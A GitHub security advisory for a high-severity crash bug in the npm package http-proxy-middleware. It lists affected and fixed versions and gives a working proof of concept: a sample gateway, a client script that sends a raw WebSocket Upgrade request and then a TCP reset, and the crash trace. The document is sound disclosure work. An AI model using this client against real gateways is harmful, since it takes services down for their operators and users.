---
id: "ghsa-hvp5-3mrg-q5hg"
title: "GHSA-hvp5-3mrg-q5hg: http-proxy-middleware: Unauthenticated remote gateway crash via an `Upgrade` request to a path outside `pathFilter` followed by a TCP RST (ws: true)"
aliases:
  - "GHSA-hvp5-3mrg-q5hg"
  - "CVE-2026-140102"
order: 79738798
ghsa:
  id: "GHSA-hvp5-3mrg-q5hg"
  severity: "HIGH"
  published: "2026-12-01T18:41:09Z"
  modified: "2026-12-01T18:41:09Z"
  ecosystems:
    - "npm"
  packages:
    - "http-proxy-middleware"
  cwes:
    - "CWE-248"
---

# GHSA-hvp5-3mrg-q5hg: http-proxy-middleware: Unauthenticated remote gateway crash via an \`Upgrade\` request to a path outside \`pathFilter\` followed by a TCP RST (ws: true)

| Field | Value |
| --- | --- |
| Advisory | GHSA-hvp5-3mrg-q5hg |
| Aliases | CVE-2026-140102 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-248](https://cwe.mitre.org/data/definitions/248.html) |
| Published | 2026-12-01T18:41:09Z |
| Modified | 2026-12-01T18:41:09Z |
| Reviewed by GitHub | 2026-12-01T18:41:09Z |
| Published by NVD | 2026-11-30T23:17:24Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | http-proxy-middleware | introduced 0.8.0, fixed 2.0.12 |  |
| npm | http-proxy-middleware | introduced 3.0.0-beta.0, fixed 3.0.11 |  |
| npm | http-proxy-middleware | introduced 4.0.0-beta.0, fixed 4.2.2 |  |

## Details

##### Proof of concept

1. run `gateway.js`
```js
import http from "http";
import { createProxyMiddleware } from "http-proxy-middleware";

const neverTrigger = () => console.log("neverTrigger");

const proxy = createProxyMiddleware({
  target: "http://example.com",
  pathFilter: "/ws",
  ws: true,
  on: { error: neverTrigger }
});
const server = http.createServer((req, res) => proxy(
  req,
  res,
  () => res.writeHead(404).end()
));
server.on("upgrade", proxy.upgrade);
server.on("error", neverTrigger);
server.on("clientError", neverTrigger);
server.listen(5056, "127.0.0.1");
```
2. run `client.js`
```js
import net from "net";

const socket = net.connect(5056, "127.0.0.1", () => {
  socket.write("GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n\r\n");
  setTimeout(() => socket.resetAndDestroy(), 100);
});
```
3. gateway process crash
```
node:events:505
    throw er; // Unhandled 'error' event
    ^

Error: read ECONNRESET
    at TCP.onStreamRead (node:internal/stream_base_commons:221:20)
Emitted 'error' event on Socket instance at:
    at emitErrorNT (node:internal/streams/destroy:170:8)
    at emitErrorCloseNT (node:internal/streams/destroy:129:3)
    at process.processTicksAndRejections (node:internal/process/task_queues:90:21) {
  errno: -54,
  code: 'ECONNRESET',
  syscall: 'read'
}

Node.js v24.22.3
```

##### Impact

A remote unauthenticated attacker can crash the whole gateway process with a single `Upgrade` request and a TCP RST, even when `on.error` and the server's `error` and `clientError` events are all handled.

## References

- WEB: <https://github.com/chimurai/http-proxy-middleware/security/advisories/GHSA-hvp5-3mrg-q5hg>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140102>
- WEB: <https://github.com/chimurai/http-proxy-middleware/pull/1328>
- WEB: <https://github.com/chimurai/http-proxy-middleware/pull/1329>
- WEB: <https://github.com/chimurai/http-proxy-middleware/pull/1330>
- WEB: <https://github.com/chimurai/http-proxy-middleware/commit/386bed662facba30c5602ca211a5399f09cdd715>
- WEB: <https://github.com/chimurai/http-proxy-middleware/commit/6911b4daefaa138767d4e4c35302b6dea2e2b64a>
- WEB: <https://github.com/chimurai/http-proxy-middleware/commit/c82e123f831bae1f46d1d06d9c035e385771b7b9>
- PACKAGE: <https://github.com/chimurai/http-proxy-middleware>
- WEB: <https://github.com/chimurai/http-proxy-middleware/releases/tag/v2.0.12>
- WEB: <https://github.com/chimurai/http-proxy-middleware/releases/tag/v3.0.11>
- WEB: <https://github.com/chimurai/http-proxy-middleware/releases/tag/v4.2.2>
